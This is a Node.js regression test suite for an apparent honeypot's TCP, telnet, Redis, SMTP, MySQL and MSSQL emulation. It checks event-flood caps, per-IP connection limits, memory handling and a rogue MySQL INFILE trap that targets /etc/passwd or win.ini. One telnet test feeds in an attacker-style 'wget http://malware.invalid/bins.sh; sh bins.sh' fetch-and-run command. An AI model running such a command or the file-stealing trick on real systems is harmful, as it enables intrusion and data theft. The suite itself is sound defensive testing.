'use strict';
// Regression tests for the core/tcp/mssql hardening (audit 2026-11-14, points 2, 3, 4, 6, 18, 19
// and the per-IP simultaneous connection cap). In-process servers on 127.0.0.1 (ports 24000-24099),
// fake public client IPs, reporter/backfire/AI stubbed, logs in a temp dir.
// Run inside the no-network sandbox: sandbox-exec -f <nonet.sb> node --test tests/core.test.js

const { test, before, after } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const net = require('net');
const path = require('path');
const v8 = require('v8');
const vm = require('vm');
const crypto = require('crypto');

const root = path.join(__dirname, '..');
const PORTS = { ftp: 24021, telnet: 24023, smtp: 24025, mysql: 24006, redis: 24079, mssql: 24033 };
const MB = 1024 * 1024;
const mb = (n) => `${(n / MB).toFixed(1)} MB`;

v8.setFlagsFromString('--expose-gc');
const gc = vm.runInNewContext('gc');

// ─── Setup: config, logger and stubs before the protocol modules load ────────
process.env.MOCK_OLLAMA = 'true';
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'honeyai-core-'));
const config = require(path.join(root, 'core/config'));
config.logging.file = path.join(tmp, 'honeyai.log');
config.logging.events_file = path.join(tmp, 'events.json');
config.logging.level = 'error';
if (config.ai) config.ai.url = 'http://127.0.0.1:24099'; // nothing listens there

// Module-level cleanup intervals (reporter, backfire, engine...) must not keep the test alive
const realSetInterval = global.setInterval;
global.setInterval = (...a) => realSetInterval(...a).unref();

const loggerModule = require(path.join(root, 'core/logger'));
const events = []; // what reaches events.json (copies: never pin the server's strings)
const realLogEvent = loggerModule.logEvent;
loggerModule.logEvent = (ev) => {
    events.push(JSON.parse(JSON.stringify(ev)));
    realLogEvent(ev);
};
const reports = [];
require(path.join(root, 'core/reporter')).report = async (ip) => { reports.push(ip); };
require(path.join(root, 'core/backfire')).scanAttackerBack = () => {};
let aiGate = null; // while set, every AI answer waits for it (keeps the command queue full)
const aiInputs = [];
require(path.join(root, 'ai/engine')).generate = async ({ attackerInput }) => {
    aiInputs.push(attackerInput);
    if (aiGate) await aiGate;
    return 'ok';
};
const downloads = []; // nothing is ever fetched from here
require(path.join(root, 'core/downloader')).processDownload = async (...a) => { downloads.push(a); };
const utils = require(path.join(root, 'core/utils'));
const tcp = require(path.join(root, 'protocols/tcp'));
const mssql = require(path.join(root, 'protocols/mssql'));
global.setInterval = realSetInterval;

// ─── Fake client IPs and loopback-only listeners ─────────────────────────────
const servers = [];
const peers = [];
const clients = [];
let fakeIp = null;
let accepted = 0;
const origListen = net.Server.prototype.listen;
net.Server.prototype.listen = function (...a) {
    if (a[1] === '0.0.0.0') a[1] = '127.0.0.1';
    servers.push(this);
    return origListen.apply(this, a);
};
const origEmit = net.Server.prototype.emit;
net.Server.prototype.emit = function (ev, sock, ...rest) {
    if (ev === 'connection' && sock && typeof sock === 'object') {
        const ip = fakeIp;
        if (ip) Object.defineProperty(sock, 'remoteAddress', { configurable: true, get: () => ip });
        peers.push(sock);
        accepted++;
    }
    return origEmit.call(this, ev, sock, ...rest);
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function waitFor(fn, ms = 3000) {
    const end = Date.now() + ms;
    while (Date.now() < end) {
        if (fn()) return true;
        await sleep(10);
    }
    return fn();
}

// Connect as `ip` (null = real 127.0.0.1). Sequential use only: waits for the server side.
async function connectAs(ip, port) {
    fakeIp = ip;
    const before = accepted;
    const s = net.connect(port, '127.0.0.1');
    s.buf = Buffer.alloc(0); // s.closed (stream getter) turns true on 'close'
    s.on('data', (d) => { s.buf = Buffer.concat([s.buf, d]); });
    s.on('error', () => {});
    clients.push(s);
    await waitFor(() => accepted > before, 2000);
    s.peer = peers[peers.length - 1]; // server-side socket (bytesRead = consumed input)
    return s;
}
const eventsOf = (ip) => events.filter((e) => e.ip === ip);
const reportsOf = (ip) => reports.filter((r) => r === ip).length;
const text = (s) => s.buf.toString('latin1');

before(async () => {
    for (const key of ['ftp', 'telnet', 'smtp', 'mysql', 'redis']) tcp.startServer(tcp.PROTOCOLS[key], PORTS[key]);
    mssql.start(PORTS.mssql);
    await Promise.all(servers.map((srv) => (srv.listening ? null : new Promise((r) => srv.once('listening', r)))));
});

after(async () => {
    aiGate = null;
    for (const s of clients) s.destroy();
    for (const s of peers) s.destroy();
    mssql.stop();
    await Promise.all(servers.map((srv) => new Promise((r) => srv.close(() => r()))));
    fs.rmSync(tmp, { recursive: true, force: true });
});

// ─── Point 6: event flood (runs first: the per-IP budget is per minute) ──────
test('point 6: one connection logs at most 2000 events, then one event_flood summary', async () => {
    const ip = '10.0.0.66'; // local origin: skips the per-IP caps, not the per-connection one
    const s = await connectAs(ip, PORTS.redis);
    const input = 'PING\r\n'.repeat(2500);
    s.write(input);
    await waitFor(() => s.peer.bytesRead >= input.length);
    await sleep(50);
    const ev = eventsOf(ip);
    const flood = ev.filter((e) => e.attack_type === 'event_flood');
    assert.strictEqual(flood.length, 1, `expected one event_flood summary, got ${flood.length} (${ev.length} events)`);
    assert.strictEqual(flood[0].truncated, true);
    assert.strictEqual(flood[0].event_count, 2000);
    assert.strictEqual(ev.length, 2001);
    assert.ok(!s.closed, 'the attacker is still served');
    assert.match(text(s), /\+PONG/);
    s.destroy();
});

test('point 6: one IP logs at most 1000 events per minute across connections; other IPs unaffected', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.60';
    for (let c = 0; c < 3; c++) {
        const s = await connectAs(ip, PORTS.redis);
        s.write('PING\r\n'.repeat(400));
        await waitFor(() => s.peer.bytesRead >= 2400);
        s.destroy();
    }
    await sleep(50);
    const ev = eventsOf(ip);
    const flood = ev.filter((e) => e.attack_type === 'event_flood');
    assert.strictEqual(flood.length, 1, `expected one event_flood summary, got ${flood.length} (${ev.length} events)`);
    assert.strictEqual(flood[0].event_count, 1000);
    assert.strictEqual(ev.length, 1001);
    assert.strictEqual(reportsOf(ip), 1000, 'no reports past the cap');

    const other = await connectAs('203.0.113.61', PORTS.redis);
    other.write('PING\r\n'.repeat(5));
    await waitFor(() => eventsOf('203.0.113.61').length >= 5);
    await sleep(50);
    assert.strictEqual(eventsOf('203.0.113.61').length, 5);
    other.destroy();
});

test('point 6: event text fields are cut to 512 chars (command 4096), objects untouched', () => {
    const args = { a: 'x'.repeat(2000) };
    const clean = utils.sanitizeEventKeys({
        protocol: 'mcp', input: 'i'.repeat(5000), user_agent: 'u'.repeat(600),
        command: 'c'.repeat(5000), tool_arguments: args, port: 22
    });
    assert.strictEqual(clean.input.length, 512);
    assert.strictEqual(clean.user_agent.length, 512);
    assert.strictEqual(clean.command.length, 4096);
    assert.strictEqual(clean.tool_arguments, args);
    assert.strictEqual(clean.port, 22);
    assert.strictEqual(utils.sanitizeEventKeys({ input: 'short' }).input, 'short');
});

// ─── Point 4: Redis cross-protocol (browser sent by a web page) ──────────────
test('point 4: HTTP request on the Redis port is one cross_protocol event, no report, closed', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.40';
    const s = await connectAs(ip, PORTS.redis);
    const body = 'SET x y\r\n'.repeat(3000);
    s.write(`POST / HTTP/1.1\r\nHost: 127.0.0.1:6379\r\nContent-Type: text/plain\r\nContent-Length: ${body.length}\r\n\r\n${body}`);
    await waitFor(() => s.closed, 2000);
    await sleep(50);
    const ev = eventsOf(ip);
    assert.strictEqual(ev.length, 1, `expected 1 event, got ${ev.length}`);
    assert.strictEqual(ev[0].attack_type, 'cross_protocol');
    assert.match(ev[0].input, /^POST \/ HTTP\/1\.1/);
    assert.strictEqual(reportsOf(ip), 0);
    assert.ok(s.closed, 'socket closed');
});

test('point 4: TLS ClientHello on the Redis port is one cross_protocol event, no report, closed', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.41';
    const s = await connectAs(ip, PORTS.redis);
    s.write(Buffer.concat([Buffer.from('16030100c8010000c40303', 'hex'), crypto.randomBytes(32)]));
    await waitFor(() => s.closed, 1500);
    await sleep(50);
    const ev = eventsOf(ip);
    assert.ok(s.closed, 'socket closed');
    assert.strictEqual(ev.length, 1);
    assert.strictEqual(ev[0].attack_type, 'cross_protocol');
    assert.match(ev[0].input, /^TLS 16030100c8/);
    assert.strictEqual(reportsOf(ip), 0);
});

test('point 4: real Redis commands (inline GET key, RESP) are still served and reported', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.42';
    const s = await connectAs(ip, PORTS.redis);
    s.write('GET foo\r\n');
    await waitFor(() => text(s).includes('$-1\r\n'));
    s.write('*1\r\n$4\r\nPING\r\n');
    await waitFor(() => text(s).includes('+PONG'));
    assert.match(text(s), /\$-1\r\n[\s\S]*\+PONG/);
    assert.strictEqual(eventsOf(ip).length, 2);
    assert.strictEqual(reportsOf(ip), 2);
    assert.ok(!s.closed);
    s.destroy();
});

// ─── Point 2: SMTP DATA ──────────────────────────────────────────────────────
async function smtpData(ip) {
    const s = await connectAs(ip, PORTS.smtp);
    await waitFor(() => text(s).startsWith('220 '));
    s.write('DATA\r\n');
    await waitFor(() => text(s).includes('354 '));
    return s;
}

test('point 2: SMTP DATA over 100000 lines gets 552 and the socket closes', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.20';
    const s = await smtpData(ip);
    const chunk = 'a\r\n'.repeat(5000);
    for (let i = 0; i < 20 && !s.closed; i++) {
        s.write(chunk);
        await sleep(3);
    }
    s.write('a\r\n.\r\n'); // line 100001, then end of data
    await waitFor(() => s.closed, 3000);
    assert.match(text(s), /^552 /m);
    assert.ok(s.closed, 'socket closed');
    assert.strictEqual(eventsOf(ip).filter((e) => e.attack_type === 'smtp_mail_data_received').length, 0);
});

test('point 2: SMTP DATA does not pile up the message in memory, head still logged', async (t) => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.22';
    const s = await smtpData(ip);
    const chunk = 'a\r\n'.repeat(5000);
    let sent = 0;
    gc();
    const h0 = process.memoryUsage().heapUsed;
    for (let i = 0; i < 20; i++) {
        const c = i < 19 ? chunk : 'a\r\n'.repeat(4999); // 99999 lines, under the line cap
        s.write(c);
        sent += c.length;
        await sleep(3);
    }
    await waitFor(() => s.peer.bytesRead >= 6 + sent);
    await sleep(20);
    gc();
    const grown = process.memoryUsage().heapUsed - h0;
    t.diagnostic(`heap growth ${mb(grown)}`);
    s.write('.\r\n');
    await waitFor(() => text(s).includes('250 2.0.0'));
    const ev = eventsOf(ip).filter((e) => e.attack_type === 'smtp_mail_data_received');
    assert.strictEqual(ev.length, 1);
    assert.strictEqual(ev[0].input, 'a\n'.repeat(250));
    assert.ok(grown < 2 * MB, `heap grew ${mb(grown)} while receiving a 300 KB message`);
    s.destroy();
});

// ─── Point 3: substring retention in the command queue ───────────────────────
test('point 3: queued commands are real copies, not slices pinning the whole line', async (t) => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.30';
    let open;
    aiGate = new Promise((r) => { open = r; }); // first command waits on the AI: the rest stay queued
    const s = await connectAs(ip, PORTS.ftp);
    await waitFor(() => text(s).startsWith('220 '));
    const N = 300;
    gc();
    const h0 = process.memoryUsage().heapUsed;
    for (let i = 0; i < N; i++) {
        const n = eventsOf(ip).length;
        s.write(String.fromCharCode(65 + (i % 26)).repeat(60000) + '\n');
        await waitFor(() => eventsOf(ip).length > n, 2000);
    }
    gc();
    const grown = process.memoryUsage().heapUsed - h0;
    t.diagnostic(`heap growth ${mb(grown)}`);
    open();
    aiGate = null;
    s.destroy();
    assert.strictEqual(eventsOf(ip).length, N);
    assert.ok(grown < 6 * MB, `heap grew ${mb(grown)} with ${N} queued 60 KB lines (512 chars kept each)`);
});

// ─── Per-IP simultaneous connections ─────────────────────────────────────────
test('limits: simultaneous connections capped per IP and protocol, local IPs exempt', () => {
    const limits = require(path.join(root, 'core/limits'));
    const held = [];
    for (let i = 0; i < limits.MAX_CONN_PER_IP; i++) {
        const r = limits.acquire('198.51.100.1', 'ftp');
        assert.ok(r);
        held.push(r);
    }
    assert.strictEqual(limits.acquire('198.51.100.1', 'ftp'), null);
    const otherProto = limits.acquire('198.51.100.1', 'redis');
    assert.ok(otherProto, 'each protocol has its own quota');
    otherProto();
    held[0]();
    held[0](); // idempotent
    held[0] = limits.acquire('198.51.100.1', 'ftp');
    assert.ok(held[0], 'slot freed by release');
    assert.strictEqual(limits.acquire('198.51.100.1', 'ftp'), null, 'a double release frees one slot only');
    for (const r of held) r();

    // IPv6 is counted per /64 (address rotation inside one prefix does not help)
    const v6 = [];
    for (let i = 1; i <= limits.MAX_CONN_PER_IP; i++) v6.push(limits.acquire(`2001:db8:1:2::${i}`, 'ftp'));
    assert.ok(v6.every(Boolean));
    assert.strictEqual(limits.acquire('2001:db8:1:2::ff', 'ftp'), null);
    for (const r of v6) r();

    // Reverse proxy / docker gateway / loopback are never limited
    for (const ip of ['127.0.0.1', '::1', '::ffff:127.0.0.1', '172.18.0.1', '10.1.2.3', '192.168.0.9', 'fd00::1']) {
        for (let i = 0; i < 50; i++) assert.ok(limits.acquire(ip, 'ftp'), `${ip} must not be limited`);
    }
    assert.strictEqual(limits.isLocal('8.8.8.8'), false);
});

test('limits: event budget ends with a single summary event per connection and per IP/minute', () => {
    const limits = require(path.join(root, 'core/limits'));
    const ev = { protocol: 'redis', ip: '10.9.9.9', input: 'x' };
    const b = limits.eventBudget('10.9.9.9', 'redis', 6379);
    for (let i = 0; i < limits.MAX_EVENTS_PER_CONN; i++) assert.strictEqual(b.take(ev), ev);
    const sum = b.take(ev);
    assert.strictEqual(sum.attack_type, 'event_flood');
    assert.strictEqual(sum.truncated, true);
    assert.strictEqual(sum.event_count, limits.MAX_EVENTS_PER_CONN);
    assert.strictEqual(b.take(ev), null);

    const ip = '198.51.100.2';
    const e2 = { protocol: 'ssh', ip };
    const b1 = limits.eventBudget(ip, 'ssh', 22);
    const b2 = limits.eventBudget(ip, 'ssh', 22);
    for (let i = 0; i < limits.MAX_EVENTS_PER_IP_MIN; i++) assert.strictEqual((i % 2 ? b1 : b2).take(e2), e2);
    const s2 = b2.take(e2);
    assert.strictEqual(s2.attack_type, 'event_flood');
    assert.strictEqual(s2.event_count, limits.MAX_EVENTS_PER_IP_MIN);
    assert.strictEqual(b1.take(e2), null, 'one summary per IP and minute');
    assert.strictEqual(limits.eventBudget(ip, 'mcp', 3000).take(e2), null, 'new connections of that IP too');
    const e3 = { protocol: 'ssh', ip: '198.51.100.3' };
    assert.strictEqual(limits.eventBudget('198.51.100.3', 'ssh', 22).take(e3), e3, 'other IPs still logged');
});

test('limits: 11th simultaneous MSSQL connection from one IP is closed, slot comes back on close', async () => {
    const ip = '203.0.113.70';
    const socks = [];
    for (let i = 0; i < 10; i++) socks.push(await connectAs(ip, PORTS.mssql));
    await sleep(100);
    assert.ok(socks.every((x) => !x.closed), 'first 10 stay open');
    const extra = await connectAs(ip, PORTS.mssql);
    await waitFor(() => extra.closed, 1500);
    assert.ok(extra.closed, '11th connection closed');
    socks[0].destroy();
    await waitFor(() => socks[0].peer.destroyed);
    await sleep(50);
    const again = await connectAs(ip, PORTS.mssql);
    await sleep(200);
    assert.ok(!again.closed, 'slot freed when a connection closes');
    for (const x of socks.concat(again)) x.destroy();
});

test('limits: 11th simultaneous FTP connection from one IP is closed (tcp.js)', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.71';
    const socks = [];
    for (let i = 0; i < 10; i++) {
        const s = await connectAs(ip, PORTS.ftp);
        await waitFor(() => text(s).startsWith('220 '));
        socks.push(s);
    }
    tcp.resetTCPRateLimits(); // the new-connections-per-minute cap is a different limit
    const extra = await connectAs(ip, PORTS.ftp);
    await waitFor(() => extra.closed, 1500);
    assert.ok(extra.closed, '11th connection closed');
    assert.strictEqual(extra.buf.length, 0, 'no banner');
    assert.ok(socks.every((x) => !x.closed));
    for (const x of socks) x.destroy();
});

// ─── Point 19: fingerprints ──────────────────────────────────────────────────
test('point 19: telnet IAC negotiation goes out as raw bytes', async () => {
    tcp.resetTCPRateLimits();
    const s = await connectAs(null, PORTS.telnet);
    await waitFor(() => text(s).includes('login: '));
    assert.strictEqual(s.buf.subarray(0, 6).toString('hex'), 'fffd03fffb01');
    assert.strictEqual(s.buf.subarray(6).toString(), '\r\nDebian GNU/Linux 12\r\n\r\nlogin: ');
    s.destroy();
});

test('point 19: Redis INFO bulk length matches its body', () => {
    const info = tcp.PROTOCOLS.redis.hardcoded.INFO;
    const m = /^\$(\d+)\r\n/.exec(info);
    assert.ok(m);
    const body = info.slice(m[0].length);
    assert.ok(body.endsWith('\r\n'));
    assert.strictEqual(Number(m[1]), Buffer.byteLength(body) - 2);
});

test('point 19: MySQL greeting salt is 20 random printable bytes per connection', async () => {
    tcp.resetTCPRateLimits();
    const banner = tcp.PROTOCOLS.mysql.banner;
    const salts = [];
    for (let i = 0; i < 2; i++) {
        const s = await connectAs(null, PORTS.mysql);
        await waitFor(() => s.buf.length >= banner.length);
        const g = s.buf.subarray(0, banner.length);
        assert.strictEqual(s.buf.length, banner.length);
        const salt = Buffer.concat([g.subarray(16, 24), g.subarray(43, 55)]);
        assert.ok(salt.every((b) => b >= 33 && b <= 126), `printable salt: ${salt.toString('hex')}`);
        // rest of the packet unchanged (length, version, capabilities, plugin name)
        assert.ok(g.subarray(0, 16).equals(banner.subarray(0, 16)));
        assert.ok(g.subarray(24, 43).equals(banner.subarray(24, 43)));
        assert.ok(g.subarray(55).equals(banner.subarray(55)));
        salts.push(salt.toString('latin1'));
        s.destroy();
    }
    assert.notStrictEqual(salts[0], '12345678123456789012');
    assert.notStrictEqual(salts[0], salts[1], 'salt changes per connection');
});

// ─── Audit 2026-12-22: telnet input ──────────────────────────────────────────
test('telnet hands the offered malware URL to the downloader and strips the trailing NUL', async () => {
    tcp.resetTCPRateLimits();
    const ip = '10.0.0.81'; // local origin: no per-line drip
    const s = await connectAs(ip, PORTS.telnet);
    s.write('root\r\0');
    s.write('\nroot\r\n');
    await waitFor(() => eventsOf(ip).some((e) => e.attack_type === 'telnet_login_success'), 5000);
    aiInputs.length = 0;
    s.write('enable\0\r\n');
    s.write('cd /tmp; wget http://malware.invalid/bins.sh; sh bins.sh\r\0\n');
    await waitFor(() => aiInputs.length >= 2);
    assert.deepStrictEqual(aiInputs, ['enable', 'cd /tmp; wget http://malware.invalid/bins.sh; sh bins.sh']);
    assert.deepStrictEqual(downloads, [['http://malware.invalid/bins.sh', ip, 'telnet']]);
    s.destroy();
});

// ─── MySQL: rogue INFILE trap and long queries ──────────────────────────────
function mysqlPacket(seq, payload) {
    const h = Buffer.alloc(4);
    h.writeUIntLE(payload.length, 0, 3);
    h[3] = seq;
    return Buffer.concat([h, payload]);
}

async function mysqlQuery(ip, query) {
    const s = await connectAs(ip, PORTS.mysql);
    await waitFor(() => s.buf.length >= 78);
    s.write(mysqlPacket(1, Buffer.concat([Buffer.alloc(32), Buffer.from('root\0')])));
    await waitFor(() => s.buf.length >= 78 + 11);
    s.write(mysqlPacket(0, Buffer.concat([Buffer.from([0x03]), Buffer.from(query)])));
    return s;
}

test('MySQL: a 65 KB query of near-matches does not block the process', async () => {
    tcp.resetTCPRateLimits();
    const ip = '203.0.113.83';
    let last = performance.now();
    let blocked = 0;
    const tick = setInterval(() => { const now = performance.now(); blocked = Math.max(blocked, now - last); last = now; }, 5);
    try {
        const s = await mysqlQuery(ip, 'select '.repeat(9361).slice(0, 65530));
        // the PING behind the query is answered once the query is done
        s.write(mysqlPacket(0, Buffer.from([0x0e])));
        assert.ok(await waitFor(() => s.buf.length >= 78 + 11 + 11 + 11, 10000), 'both answered');
        await sleep(10);
        assert.ok(blocked < 200, `event loop blocked ${blocked.toFixed(0)} ms`);
        s.destroy();
    } finally { clearInterval(tick); }
});

test('a client that sends and never reads is cut', async () => {
    const s = await connectAs('10.0.0.84', PORTS.redis); // local origin: no per-IP event cap
    s.pause();
    const send = setInterval(() => s.write('INFO\r\n'.repeat(200)), 5);
    try {
        assert.ok(await waitFor(() => s.peer.destroyed, 5000), `not cut, ${mb(s.peer.writableLength)} pending`);
    } finally {
        clearInterval(send);
        s.destroy();
    }
});

test('MySQL INFILE: size and name in the event, content never on disk or in the log; empty file ignored', async () => {
    tcp.resetTCPRateLimits();
    const exfilDir = path.join(root, 'logs/exfiltrated');
    const filesBefore = fs.existsSync(exfilDir) ? fs.readdirSync(exfilDir) : [];
    const secret = 'THIRD-PARTY-SECRET';
    const utf16 = await mysqlQuery('203.0.113.82', 'select * from users'); // starts with 0xFF, like an error packet
    await waitFor(() => eventsOf('203.0.113.82').some((e) => e.attack_type === 'mysql_rogue_infile_triggered'));
    utf16.write(mysqlPacket(2, Buffer.from(`\xff\xfe\x01${secret}`, 'latin1')));
    assert.ok(await waitFor(() => utf16.readableEnded || utf16.closed, 5000));
    for (const [ip, parts] of [['203.0.113.80', [Buffer.from(secret), Buffer.alloc(900000, 0xff)]], ['203.0.113.81', []]]) {
        const s = await mysqlQuery(ip, 'select * from users');
        await waitFor(() => eventsOf(ip).some((e) => e.attack_type === 'mysql_rogue_infile_triggered'));
        parts.forEach((part, i) => s.write(mysqlPacket(2 + i, part)));
        s.write(mysqlPacket(2 + parts.length, Buffer.alloc(0)));
        assert.ok(await waitFor(() => s.readableEnded || s.closed, 5000), 'trap closed the session');
        const done = eventsOf(ip).filter((e) => e.attack_type === 'mysql_rogue_infile_completed');
        if (parts.length === 0) {
            assert.deepStrictEqual(done, [], 'no event for an empty file');
        } else {
            assert.strictEqual(done.length, 1);
            assert.strictEqual(done[0].exfil_bytes, secret.length + 900000);
            assert.ok(['/etc/passwd', 'C:\\Windows\\win.ini'].includes(done[0].target_file));
        }
        s.destroy();
    }
    assert.deepStrictEqual(fs.existsSync(exfilDir) ? fs.readdirSync(exfilDir) : [], filesBefore, 'nothing saved');
    assert.ok(!JSON.stringify(events).includes(secret));
    for (const f of [config.logging.file, config.logging.events_file]) {
        assert.ok(!fs.existsSync(f) || !fs.readFileSync(f, 'utf8').includes(secret), f);
    }
});
